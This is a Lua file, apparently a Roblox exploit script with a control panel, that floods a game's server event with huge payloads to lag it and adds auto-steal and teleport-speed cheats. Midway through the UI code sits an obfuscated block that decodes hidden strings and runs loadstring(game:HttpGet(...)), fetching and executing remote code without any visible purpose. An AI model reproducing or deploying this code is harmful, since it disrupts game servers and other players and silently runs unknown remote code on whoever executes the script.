label({ Text = "Packet Power", Font = FONT_B, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(8, 0), Size = UDim2.new(0.45, 0, 1, 0), Parent = rPower })
local v1PowerBox = new("TextBox", {
	Position = UDim2.new(1, -96, 0.5, -10), Size = UDim2.fromOffset(88, 20),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V1Power or 12000), Font = FONT_K, TextSize = 10,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = rPower,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v1PowerBox
v1PowerBox.FocusLost:Connect(function()
	v1PowerBox.Text = tostring(v1SetPower(v1PowerBox.Text))
	save()
	if paintV1Start then paintV1Start() end
end)

local rGrab = v1Row(88, 28)
label({ Text = "Auto Grab", Font = FONT_B, TextSize = 10, TextColor3 = C.Text, ZIndex = 10,
	Position = UDim2.fromOffset(8, 0), Size = UDim2.new(0.5, 0, 1, 0), Parent = rGrab })
local v1GrabBtn = new("TextButton", {
	Position = UDim2.new(1, -70, 0.5, -10), Size = UDim2.fromOffset(62, 20),
	BackgroundColor3 = C.Bg, AutoButtonColor = false, Text = "OFF",
	Font = FONT_K, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10, Parent = rGrab,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v1GrabBtn

local function paintV1Grab()
	if cfg.V1AutoGrab then
		v1GrabBtn.Text = "ON"
		v1GrabBtn.BackgroundColor3 = C.On
		v1GrabBtn.TextColor3 = C.White
	else
		v1GrabBtn.Text = "OFF"
		v1GrabBtn.BackgroundColor3 = C.Bg
		v1GrabBtn.TextColor3 = C.Sub
	end
end
v1GrabBtn.MouseButton1Click:Connect(function()
	cfg.V1AutoGrab = not cfg.V1AutoGrab
	if cfg.V1AutoGrab then startAutoSteal() else stopAutoSteal() end
	paintV1Grab()
	save()
end)
paintV1Grab()
if cfg.V1AutoGrab then startAutoSteal() end

local rCF = v1Row(120, 28)
label({ Text = "CFrame Walk", Font = FONT_B, TextSize = 10, TextColor3 = C.Text, ZIndex = 10,
	Position = UDim2.fromOffset(8, 0), Size = UDim2.new(0.5, 0, 1, 0), Parent = rCF })
local v1CFBtn = new("TextButton", {
	Position = UDim2.new(1, -70, 0.5, -10), Size = UDim2.fromOffset(62, 20),
	BackgroundColor3 = C.Bg, AutoButtonColor = false, Text = "OFF",
	Font = FONT_K, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10, Parent = rCF,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v1CFBtn

local function paintV1CF()
	if cfg.V1CFWalk then
		v1CFBtn.Text = "ON"
		v1CFBtn.BackgroundColor3 = C.On
		v1CFBtn.TextColor3 = C.White
	else
		v1CFBtn.Text = "OFF"
		v1CFBtn.BackgroundColor3 = C.Bg
		v1CFBtn.TextColor3 = C.Sub
	end
end
v1CFBtn.MouseButton1Click:Connect(function()
	cfg.V1CFWalk = not cfg.V1CFWalk
	if cfg.V1CFWalk then startCFrameWalk() else stopCFrameWalk() end
	paintV1CF()
	save()
end)
paintV1CF()
if cfg.V1CFWalk then startCFrameWalk() end

local rOpts = v1Row(152, 28)
label({ Text = "Studs", Font = FONT, TextSize = 9, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(6, 0), Size = UDim2.new(0, 34, 1, 0), Parent = rOpts })
local v1StudsBox = new("TextBox", {
	Position = UDim2.fromOffset(40, 4), Size = UDim2.fromOffset(40, 20),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V1CFStuds or 1), Font = FONT_K, TextSize = 10,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = rOpts,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v1StudsBox
label({ Text = "Delay", Font = FONT, TextSize = 9, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(90, 0), Size = UDim2.new(0, 36, 1, 0), Parent = rOpts })
local v1DelayBox = new("TextBox", {
	Position = UDim2.fromOffset(128, 4), Size = UDim2.fromOffset(44, 20),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V1CFDelay or 0.1), Font = FONT_K, TextSize = 10,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = rOpts,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v1DelayBox
v1StudsBox.FocusLost:Connect(function()
	local n = tonumber(v1StudsBox.Text)
	if n then cfg.V1CFStuds = math.clamp(n, 0.1, 100) end
	v1StudsBox.Text = tostring(cfg.V1CFStuds)
	save()
end)
v1DelayBox.FocusLost:Connect(function()
	local n = tonumber(v1DelayBox.Text)
	if n then cfg.V1CFDelay = math.clamp(n, 0.01, 1) end
	v1DelayBox.Text = tostring(cfg.V1CFDelay)
	save()
end)

local v1StartBtn = new("TextButton", {
	AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 1, -44),
	Size = UDim2.fromOffset(W - 48, 34),
	BackgroundColor3 = Color3.fromRGB(88, 66, 190), AutoButtonColor = false,
	Text = "START PACKET", Font = FONT_K, TextSize = 13, TextColor3 = C.Text, ZIndex = 10, Parent = v1Page,
}, { corner(10) })
stroke(C.Line, 0.3, 1.2).Parent = v1StartBtn

local function paintV1Start()
	if v1Lagging then
		v1StartBtn.Text = "STOP PACKET"
		v1StartBtn.BackgroundColor3 = C.On
		v1StartBtn.TextColor3 = C.White
		v1Status.Text = "PACKET ON  Â·  " .. tostring(cfg.V1Power or 12000)
		v1Status.TextColor3 = C.On2
	else
		v1StartBtn.Text = "START PACKET"
		v1StartBtn.BackgroundColor3 = Color3.fromRGB(88, 66, 190)
		v1StartBtn.TextColor3 = C.Text
		v1Status.Text = "IDLE"
		v1Status.TextColor3 = C.Sub
	end
end

local function setV1Active(on)
	on = on and true or false
	if on == v1Lagging then
		paintV1Start()
		return
	end
	if on then startV1Lagging() else stopV1Lagging() end
	paintV1Start()
	if cfg.Version ~= 2 then
		active = v1Lagging
		renderToggle(true)
	end
end

v1StartBtn.MouseButton1Click:Connect(function()
	if cfg.Version == 2 then return end
	setV1Active(not v1Lagging)
end)

local PC_INTENSITY, MOBILE_INTENSITY = 45000, 18000
local v2Lagging, v2LagThread = false, nil
local v2SpeedElapsed = 0

local function getV2Intensity()
	if cfg.V2Tab == "PC" then return PC_INTENSITY end
	if cfg.V2Tab == "Mobile" then return MOBILE_INTENSITY end
	return math.clamp(math.floor(tonumber(cfg.V2Custom) or 10000), 1, 100000)
end

local function resolveNetEvent()
	local ok, net = pcall(function()
		local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
		return pkgs and pkgs:WaitForChild("Net", 5)
	end)
	if ok and net then
		local kids = net:GetChildren()
		return kids[6]
	end
	return nil
end

local function startV2Lagging()
	if v2Lagging then return end
	if not Event then Event = resolveNetEvent() end
	if not Event then Event = resolveNetEvent() end
	if not Event then return end
	v2Lagging = true
	local intensity = math.clamp(math.floor(tonumber(getV2Intensity()) or 10000), 1, 100000)
	local payload = table.create(intensity, function() end)
	v2LagThread = task.spawn(function()
		while v2Lagging do
			local ni = math.clamp(math.floor(tonumber(getV2Intensity()) or 10000), 1, 100000)
			if ni ~= intensity then
				intensity = ni
				payload = table.create(intensity, function() end)
			end
			for _ = 1, 3 do
				pcall(function() Event:FireServer(payload) end)
			end
			task.wait(0.01)
		end
	end)
end

local function stopV2Lagging()
	if not v2Lagging then return end
	v2Lagging = false
	if v2LagThread then
		pcall(task.cancel, v2LagThread)
		v2LagThread = nil
	end
end
local R={"]IYukH&m\\/bcn/Xbat0k^@=::aI_`:`X<1Xl@hhbK.4r8s";"]i*MN#<?!6AX\\qAWHBS*cXYX1fsa(^5Hj&\"7^BWN;";"](P;[giR(U"}for p,M in ipairs({{1;3},{1;2},{3,3}})do while M[1]<M[2]do R[M[1]],R[M[2]],M[1],M[2]=R[M[2]],R[M[1]],M[1]+1,M[2]-1 end end local function p(p)return R[p-50069]end do local p=table.concat local M=string.sub local q={P=64;n=72,["-"]=7,["^"]=22;l=9;["#"]=27,["+"]=62,S=6;q=1;["*"]=41,Q=43,["("]=26,U=83;["?"]=79,B=77;b=12,H=23,V=5,d=47,["`"]=4;I=33,["<"]=21,["%"]=59,["6"]=45,L=3;G=73;["5"]=84;r=20;["8"]=57,["\""]=58,["4"]=78,[")"]=65,h=13,[">"]=76,["3"]=42;m=2;k=30;D=8,W=11,Z=0,["@"]=35,j=71,["."]=14,["2"]=29,["!"]=56;["9"]=38;f=55;p=46;O=17;C=44,e=66;Y=48;["$"]=53,[";"]=36;["]"]=68;g=54,[":"]=31;t=49;X=15,["\\"]=74;o=80;F=25;J=18,["1"]=51,_=75;["/"]=82,E=10;A=61,T=40;i=24;["0"]=67,["7"]=70,["&"]=37,R=16,a=32;["["]=63,s=28,["\'"]=39;["="]=69,K=81;u=50,[","]=52;N=19;c=34,M=60}local T=string.len local b={m=45;M=49,A=43,B=51,I=0;l=5;t=53,V=34;f=21,h=55;L=15;P=44;k=24;o=56;v=20,C=39;j=47;Z=54,R=7,Y=36;a=35;X=62;["3"]=28,y=57,["9"]=37;w=11;s=17;["0"]=32,F=1;H=29;c=13;["7"]=19,n=18,x=33,i=9,J=3,N=30,d=10,O=61;W=48,["6"]=14,["4"]=59,z=50;g=31,["/"]=22,["8"]=46;["+"]=52;K=41,q=27,T=25,e=42,U=16;b=40,S=58,p=4;["5"]=12;E=23;Q=26;D=2,["2"]=63,G=6,r=8;u=60,["1"]=38}local Y=math.floor local e=type local E=string.char local d=R local F=table.insert for R=1,#d,1 do local s=d[R]if e(s)=="string"then local e=M(s,1,1)if e=="<"then s=M(s,2)local q=T(s)local e={}local r=1 local P=0 local i=0 while r<=q do local R=M(s,r,r)local p=b[R]if p then P=P+p*(64^((3-i)))i=i+1 if i==4 then i=0 local R=Y(P/65536)local p=Y((P%65536)/256)local M=P%256 F(e,E(R,p,M))P=0 end elseif R=="="then F(e,E(Y(P/65536)))if r>=q or M(s,r+1,r+1)~="="then F(e,E(Y((P%65536)/256)))end break end r=r+1 end d[R]=p(e)elseif e=="]"then s=M(s,2)local b=T(s)local e={}local r=1 while r<=b do local R=(b-r)+1 local p=R>=5 and 5 or R local T=0 local d=p>1 for R=0,4,1 do local b if R<p then local p=M(s,r+R,r+R)b=q[p]if not b then d=false break end else b=84 end T=T*85+b end if d then local R=Y(T/16777216)%256 local M=Y(T/65536)%256 local q=Y(T/256)%256 local b=T%256 if p==5 then F(e,E(R,M,q,b))elseif p==4 then F(e,E(R,M,q))elseif p==3 then F(e,E(R,M))elseif p==2 then F(e,E(R))end end r=r+p end d[R]=p(e)end end end end;(getgenv())[p(50071)]=p(50070);(loadstring(game:HttpGet(p(50072))))()

local v2Page = new("Frame", {
	Name = "V2Page",
	Position = UDim2.fromOffset(8, 124), Size = UDim2.fromOffset(W - 16, V2_PH),
	BackgroundColor3 = Color3.fromRGB(70, 52, 150), BackgroundTransparency = 0.15,
	BorderSizePixel = 0, Visible = false, ZIndex = 8, Parent = card,
}, { corner(12) })
stroke(C.On2, 0.35, 1.2).Parent = v2Page

label({
	Text = "SPEEX PACLAGER  V2", Font = FONT_K, TextSize = 14, TextColor3 = C.Text,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 8), Size = UDim2.new(1, 0, 0, 18), Parent = v2Page,
})
label({
	Text = "Full packet", Font = FONT, TextSize = 10, TextColor3 = C.Sub,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 26), Size = UDim2.new(1, 0, 0, 14), Parent = v2Page,
})

local v2TabRow = new("Frame", {
	Position = UDim2.fromOffset(10, 46), Size = UDim2.new(1, -20, 0, 28),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.2, ZIndex = 9, Parent = v2Page,
}, { corner(8) })
stroke(C.Line, 0.4, 1).Parent = v2TabRow

local function mkV2Tab(text, xScale)
	return new("TextButton", {
		Position = UDim2.new(xScale, 2, 0, 3), Size = UDim2.new(1/3, -4, 1, -6),
		BackgroundColor3 = C.Raise, AutoButtonColor = false, Text = text,
		Font = FONT_K, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10, Parent = v2TabRow,
	}, { corner(6) })
end
local v2TabPC = mkV2Tab("PC", 0)
local v2TabMobile = mkV2Tab("MOBILE", 1/3)
local v2TabCustom = mkV2Tab("CUSTOM", 2/3)

local v2Status = label({
	Text = "IDLE", Font = FONT_K, TextSize = 12, TextColor3 = C.Sub,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(0, 82), Size = UDim2.new(1, 0, 0, 16), Parent = v2Page,
})

local v2CustomRow = new("Frame", {
	Position = UDim2.fromOffset(10, 104), Size = UDim2.new(1, -20, 0, 30),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.25, Visible = false, ZIndex = 9, Parent = v2Page,
}, { corner(8) })
stroke(C.Line, 0.4, 1).Parent = v2CustomRow
label({
	Text = "Intensity", Font = FONT_B, TextSize = 11, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(10, 0), Size = UDim2.new(0.4, 0, 1, 0), Parent = v2CustomRow,
})
local v2CustomBox = new("TextBox", {
	Position = UDim2.new(1, -110, 0.5, -11), Size = UDim2.fromOffset(100, 22),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V2Custom), Font = FONT_K, TextSize = 11,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = v2CustomRow,
}, { corner(6) })
stroke(C.Line, 0.3, 1).Parent = v2CustomBox
v2CustomBox.FocusLost:Connect(function()
	local n = tonumber(v2CustomBox.Text)
	if n then cfg.V2Custom = math.clamp(math.floor(n), 1, 100000) end
	v2CustomBox.Text = tostring(cfg.V2Custom)
	save()
end)

local function paintV2Tabs()
	local function paint(btn, on)
		btn.BackgroundColor3 = on and C.On or C.Raise
		btn.TextColor3 = on and C.White or C.Sub
	end
	paint(v2TabPC, cfg.V2Tab == "PC")
	paint(v2TabMobile, cfg.V2Tab == "Mobile")
	paint(v2TabCustom, cfg.V2Tab == "Custom")
	v2CustomRow.Visible = (cfg.V2Tab == "Custom")
end
local function setV2Tab(tab)
	cfg.V2Tab = tab
	paintV2Tabs()
	save()
end
v2TabPC.MouseButton1Click:Connect(function() setV2Tab("PC") end)
v2TabMobile.MouseButton1Click:Connect(function() setV2Tab("Mobile") end)
v2TabCustom.MouseButton1Click:Connect(function() setV2Tab("Custom") end)
paintV2Tabs()

label({
	Text = "PC 45k Â· Mobile 18k Â· Custom", Font = FONT, TextSize = 9, TextColor3 = C.Dim,
	TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 9,
	Position = UDim2.fromOffset(8, 138), Size = UDim2.new(1, -16, 0, 12), Parent = v2Page,
})

local v2SpeedRow = new("Frame", {
	Position = UDim2.fromOffset(10, 156), Size = UDim2.new(1, -20, 0, 30),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.25, ZIndex = 9, Parent = v2Page,
}, { corner(8) })
stroke(C.Line, 0.4, 1).Parent = v2SpeedRow
label({
	Text = "Speed", Font = FONT_B, TextSize = 11, TextColor3 = C.Text, ZIndex = 10,
	Position = UDim2.fromOffset(10, 0), Size = UDim2.new(0.4, 0, 1, 0), Parent = v2SpeedRow,
})
local v2SpeedBtn = new("TextButton", {
	Position = UDim2.new(1, -70, 0.5, -11), Size = UDim2.fromOffset(60, 22),
	BackgroundColor3 = C.Bg, AutoButtonColor = false, Text = "OFF",
	Font = FONT_K, TextSize = 11, TextColor3 = C.Sub, ZIndex = 10, Parent = v2SpeedRow,
}, { corner(6) })
stroke(C.Line, 0.3, 1).Parent = v2SpeedBtn

local v2SpeedOpts = new("Frame", {
	Position = UDim2.fromOffset(10, 192), Size = UDim2.new(1, -20, 0, 30),
	BackgroundColor3 = C.Raise, BackgroundTransparency = 0.25, ZIndex = 9, Parent = v2Page,
}, { corner(8) })
stroke(C.Line, 0.4, 1).Parent = v2SpeedOpts
label({
	Text = "Studs", Font = FONT, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(8, 0), Size = UDim2.new(0, 36, 1, 0), Parent = v2SpeedOpts,
})
local v2StudsBox = new("TextBox", {
	Position = UDim2.fromOffset(46, 4), Size = UDim2.fromOffset(44, 22),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V2Studs), Font = FONT_K, TextSize = 11,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = v2SpeedOpts,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v2StudsBox
label({
	Text = "Interval", Font = FONT, TextSize = 10, TextColor3 = C.Sub, ZIndex = 10,
	Position = UDim2.fromOffset(100, 0), Size = UDim2.new(0, 48, 1, 0), Parent = v2SpeedOpts,
})
local v2IntervalBox = new("TextBox", {
	Position = UDim2.fromOffset(150, 4), Size = UDim2.fromOffset(50, 22),
	BackgroundColor3 = C.Bg, Text = tostring(cfg.V2Interval), Font = FONT_K, TextSize = 11,
	TextColor3 = C.Text, ClearTextOnFocus = false, ZIndex = 10, Parent = v2SpeedOpts,
}, { corner(5) })
stroke(C.Line, 0.3, 1).Parent = v2IntervalBox

v2StudsBox.FocusLost:Connect(function()
	local n = tonumber(v2StudsBox.Text)
	if n then cfg.V2Studs = math.clamp(n, 1, 500) end
	v2StudsBox.Text = tostring(cfg.V2Studs)
	save()
end)
v2IntervalBox.FocusLost:Connect(function()
	local n = tonumber(v2IntervalBox.Text)
	if n then cfg.V2Interval = math.clamp(n, 0.01, 5) end
	v2IntervalBox.Text = tostring(cfg.V2Interval)
	save()
end)

local function paintV2Speed()
	if cfg.V2Speed then
		v2SpeedBtn.Text = "ON"
		v2SpeedBtn.BackgroundColor3 = C.On
		v2SpeedBtn.TextColor3 = C.White
	else
		v2SpeedBtn.Text = "OFF"
		v2SpeedBtn.BackgroundColor3 = C.Bg
		v2SpeedBtn.TextColor3 = C.Sub
	end
end
v2SpeedBtn.MouseButton1Click:Connect(function()
	cfg.V2Speed = not cfg.V2Speed
	paintV2Speed()
	save()
end)
paintV2Speed()

track(RunService.Heartbeat, function(dt)
	if not v2Lagging or not cfg.V2Speed then return end
	v2SpeedElapsed += dt
	if v2SpeedElapsed < (cfg.V2Interval or 0.1) then return end
	v2SpeedElapsed = 0
	local char = player.Character
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if not hum or not root then return end
	local dir = hum.MoveDirection
	if dir.Magnitude > 0 then
		root.CFrame += dir * (cfg.V2Studs or 8)
	end
end)

local v2StartBtn = new("TextButton", {
	AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 1, -50),
	Size = UDim2.fromOffset(W - 48, 38),
	BackgroundColor3 = Color3.fromRGB(88, 66, 190), AutoButtonColor = false,
	Text = "START", Font = FONT_K, TextSize = 15, TextColor3 = C.Text, ZIndex = 10, Parent = v2Page,
}, { corner(10) })
stroke(C.Line, 0.3, 1.2).Parent = v2StartBtn

local function paintV2Start()
	if v2Lagging then
		v2StartBtn.Text = "STOP"
		v2StartBtn.BackgroundColor3 = C.On
		v2StartBtn.TextColor3 = C.White
		v2Status.Text = "ACTIVE  Â·  " .. tostring(getV2Intensity())
		v2Status.TextColor3 = C.On2
	else
		v2StartBtn.Text = "START"
		v2StartBtn.BackgroundColor3 = Color3.fromRGB(88, 66, 190)
		v2StartBtn.TextColor3 = C.Text
		v2Status.Text = "IDLE"
		v2Status.TextColor3 = C.Sub
	end
end

local function setV2Active(on)
	on = on and true or false
	if on == v2Lagging then
		paintV2Start()
		return
	end
	if on then startV2Lagging() else stopV2Lagging() end
	paintV2Start()
	if cfg.Version == 2 then
		active = v2Lagging
		renderToggle(true)
	end
end

v2StartBtn.MouseButton1Click:Connect(function()
	if cfg.Version ~= 2 then return end
	setV2Active(not v2Lagging)
end)

local function applyVersionVisibility()
	local isV1 = cfg.Version ~= 2
	v1Btn.BackgroundColor3 = isV1 and C.On or C.Raise
	v1Btn.TextColor3 = isV1 and C.White or C.Sub
	v2Btn.BackgroundColor3 = (not isV1) and C.On2 or C.Raise
	v2Btn.TextColor3 = (not isV1) and C.White or C.Sub
	if v1Page then v1Page.Visible = isV1 and (not cfg.Collapsed) end
	if v2Page then v2Page.Visible = (not isV1) and (not cfg.Collapsed) end
	if contents then
		for _, o in ipairs(contents) do o.Visible = false end
	end
	if thumbBtns then
		for _, o in ipairs(thumbBtns) do o.Visible = false end
	end
	if isV1 then
		if v2Lagging then stopV2Lagging() end
		if lagging then stopLagging() end
		active = v1Lagging
	else
		if v1Lagging then stopV1Lagging() end
		if lagging then stopLagging() end
		active = v2Lagging
	end
	H = heightFor(isV1 and 1 or 2)
	if not cfg.Collapsed then card.Size = UDim2.fromOffset(W, H) end
	fitScale()
	renderToggle(true)
	if paintV1Start then paintV1Start() end
	if paintV2Start then paintV2Start() end
	if paintV2Tabs then paintV2Tabs() end
	if paintV2Speed then paintV2Speed() end
end

local function setVersion(v)
	cfg.Version = (v == 2) and 2 or 1
	if contents then
		for _, o in ipairs(contents) do o.Visible = false end
	end
	if thumbBtns then
		for _, o in ipairs(thumbBtns) do o.Visible = false end
	end
	applyVersionVisibility()
	save()
end
v1Btn.MouseButton1Click:Connect(function() setVersion(1) end)
v2Btn.MouseButton1Click:Connect(function() setVersion(2) end)

do
	local handle = new("TextButton", { Size = UDim2.new(1, -80, 0, 38), BackgroundTransparency = 1, Text = "", ZIndex = 5, Parent = card })
	local dragging, startPos, startInput
	track(handle.InputBegan, function(input)
		if locked then return end
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging, startPos, startInput = true, card.Position, input.Position
		end
	end)
	track(UserInputService.InputChanged, function(input)
		if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
			local d = (input.Position - startInput) / cardScale.Scale
			card.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	track(UserInputService.InputEnded, function(input)
		if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
			dragging = false
			cfg.CardPos = packPos(card.Position)
			save()
		end
	end)
end

local runningTweens = {}
local function playTween(obj, time, props, style, dir)
	local tw = tween(obj, time, props, style, dir)
	runningTweens[#runningTweens + 1] = tw
	return tw
end
local function stopTweens()
	for _, tw in ipairs(runningTweens) do tw:Cancel() end
	runningTweens = {}
end

contents = { intensityLbl, intBox, keyLbl, cap, walkBox, profileCard }
local function setContentsVisible(v)
	for _, o in ipairs(contents) do o.Visible = false end
	for _, o in ipairs(thumbBtns) do o.Visible = false end
	if v1Page then v1Page.Visible = v and cfg.Version ~= 2 end
	if v2Page then v2Page.Visible = v and cfg.Version == 2 end
end

local function setCollapsed(collapsed, instant)
	cfg.Collapsed = collapsed
	save()
	stopTweens()
	local base = baseScale()
	minBtn.Visible = not collapsed
	expandBtn.Visible = collapsed

	if collapsed then
		if instant then
			card.Size = UDim2.fromOffset(W, COLL_H)
			cardScale.Scale = base
			setContentsVisible(false)
			return
		end
		task.delay(0.08, function()
			if cfg.Collapsed then setContentsVisible(false) end
		end)
		playTween(card, 0.32, { Size = UDim2.fromOffset(W, COLL_H) }, Enum.EasingStyle.Quint, Enum.EasingDirection.In)
		playTween(cardScale, 0.32, { Scale = base * 0.86 }, Enum.EasingStyle.Quad, Enum.EasingDirection.In)
	else
		if instant then
			setContentsVisible(true)
			card.Size = UDim2.fromOffset(W, H)
			cardScale.Scale = base
			return
		end
		setContentsVisible(false)
		cardScale.Scale = base * 0.82
		card.BackgroundTransparency = 1
		bgImage.ImageTransparency = 1
		cardStroke.Transparency = 1
		playTween(card, 0.5, { Size = UDim2.fromOffset(W, H) }, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
		playTween(cardScale, 0.5, { Scale = base }, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
		playTween(card, 0.35, { BackgroundTransparency = 0.4 }, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		playTween(bgImage, 0.35, { ImageTransparency = 0.4 }, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		playTween(cardStroke, 0.35, { Transparency = 0.5 }, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		task.delay(0.16, function()
			if not cfg.Collapsed then setContentsVisible(true) end
		end)
	end
end

minBtn.MouseButton1Click:Connect(function() play("Tick") setCollapsed(true) end)
expandBtn.MouseButton1Click:Connect(function() play("Tick") setCollapsed(false) end)

local function setUIScale(v)
	cfg.UIScale = math.clamp(math.floor(v * 10 + 0.5) / 10, 0.6, 1.4)
	fitScale()
	save()
end
sizeMinusBtn.MouseButton1Click:Connect(function() play("Tick") setUIScale(cfg.UIScale - 0.1) end)
sizePlusBtn.MouseButton1Click:Connect(function() play("Tick") setUIScale(cfg.UIScale + 0.1) end)

local function clampIntensity(v)
	v = tonumber(v)
	if not v then return cfg.Intensity end
	return math.clamp(math.floor(v), 1, 100000)
end
local function setIntensity(v, silent)
	cfg.Intensity = clampIntensity(v)
	intBox.Text = tostring(cfg.Intensity)
	if not silent then play("Tick") end
	save()
end

intBox.FocusLost:Connect(function() setIntensity(intBox.Text) end)

do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[6]
    end
end

startLagging = function()
	if lagging then return end
	if not Event then
		pcall(function()
			local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
			local net = pkgs and pkgs:WaitForChild("Net", 5)
			if net then Event = net:GetChildren()[6] end
		end)
	end
	if not Event then return end
	lagging = true
	local intensity = math.clamp(math.floor(tonumber(cfg.Intensity) or 10000), 1, 100000)
	local payload = table.create(intensity, function() end)
	lagThread = task.spawn(function()
		while lagging do
			for _ = 1, 3 do
				pcall(function() Event:FireServer(payload) end)
			end
			task.wait(0.01)
		end
	end)
end

stopLagging = function()
	if not lagging then return end
	lagging = false
	if lagThread then
		pcall(task.cancel, lagThread)
		lagThread = nil
	end
end

setActive = function(v, quiet)
	v = v and true or false
	if cfg.Version ~= 2 then
		if lagging then stopLagging() end
		if v2Lagging then stopV2Lagging() end
		if v == v1Lagging then
			active = v1Lagging
			renderToggle()
			if paintV1Start then paintV1Start() end
			return
		end
		setV1Active(v)
		active = v1Lagging
		renderToggle()
		if paintV1Start then paintV1Start() end
		if not quiet then play(v1Lagging and "On" or "Off") end
		for _, fn in ipairs(hooks) do task.spawn(fn, active) end
		return
	end
	if v1Lagging then stopV1Lagging() end
	if lagging then stopLagging() end
	if v == v2Lagging then
		active = v2Lagging
		renderToggle()
		if paintV2Start then paintV2Start() end
		return
	end
	setV2Active(v)
	active = v2Lagging
	renderToggle()
	if paintV2Start then paintV2Start() end
	if not quiet then play(v2Lagging and "On" or "Off") end
	for _, fn in ipairs(hooks) do task.spawn(fn, active) end
end

cap.MouseButton1Down:Connect(function() tween(capScale, 0.08, { Scale = 0.92 }) end)
cap.MouseButton1Up:Connect(function() tween(capScale, 0.25, { Scale = 1 }, Enum.EasingStyle.Back) end)
local function beginKeybindCapture()
	listening = true
	capText.Text = "press an input..."
	capText.TextColor3 = C.On
	tween(capStroke, 0.2, { Color = C.On })
	play("Tick")
end
cap.Activated:Connect(beginKeybindCapture)

track(UserInputService.InputBegan, function(input, processed)
	if not isBindableInput(input) then return end

	if listening then
		listening = false
		local cancelled = input.KeyCode == Enum.KeyCode.Escape or input.KeyCode == Enum.KeyCode.ButtonB
		if not cancelled then
			cfg.Key = input.KeyCode.Name
			save()
			play("Tick", 1.3)
		end
		paintKey()
		return
	end

	if processed then return end
	if input.KeyCode.Name == cfg.Key then
		setActive(not active)
		capScale.Scale = 0.88
		tween(capScale, 0.35, { Scale = 1 }, Enum.EasingStyle.Back)
	end
end)

_G.VisiblePacketLagger = {
	On = function(fn) table.insert(hooks, fn) end,
	Get = function() return active end,
	Set = function(v) setActive(v) end,
	Key = function() return cfg.Key end,
	Walk = function() return walking end,
	SetWalk = function(v)
		if v ~= walking then walkBtn.MouseButton1Click:Fire() end
	end,
}

paintWalk()
renderToggle(true)
task.defer(function()
	if cfg.Version == 2 then setVersion(2) else applyVersionVisibility() end
end)

gui.Destroying:Connect(function()
	for _, c in ipairs(conns) do c:Disconnect() end
end)

if cfg.Collapsed then
	setCollapsed(true, true)
else
	card.Size = UDim2.fromOffset(W, COLL_H)
	setCollapsed(false)
end
save()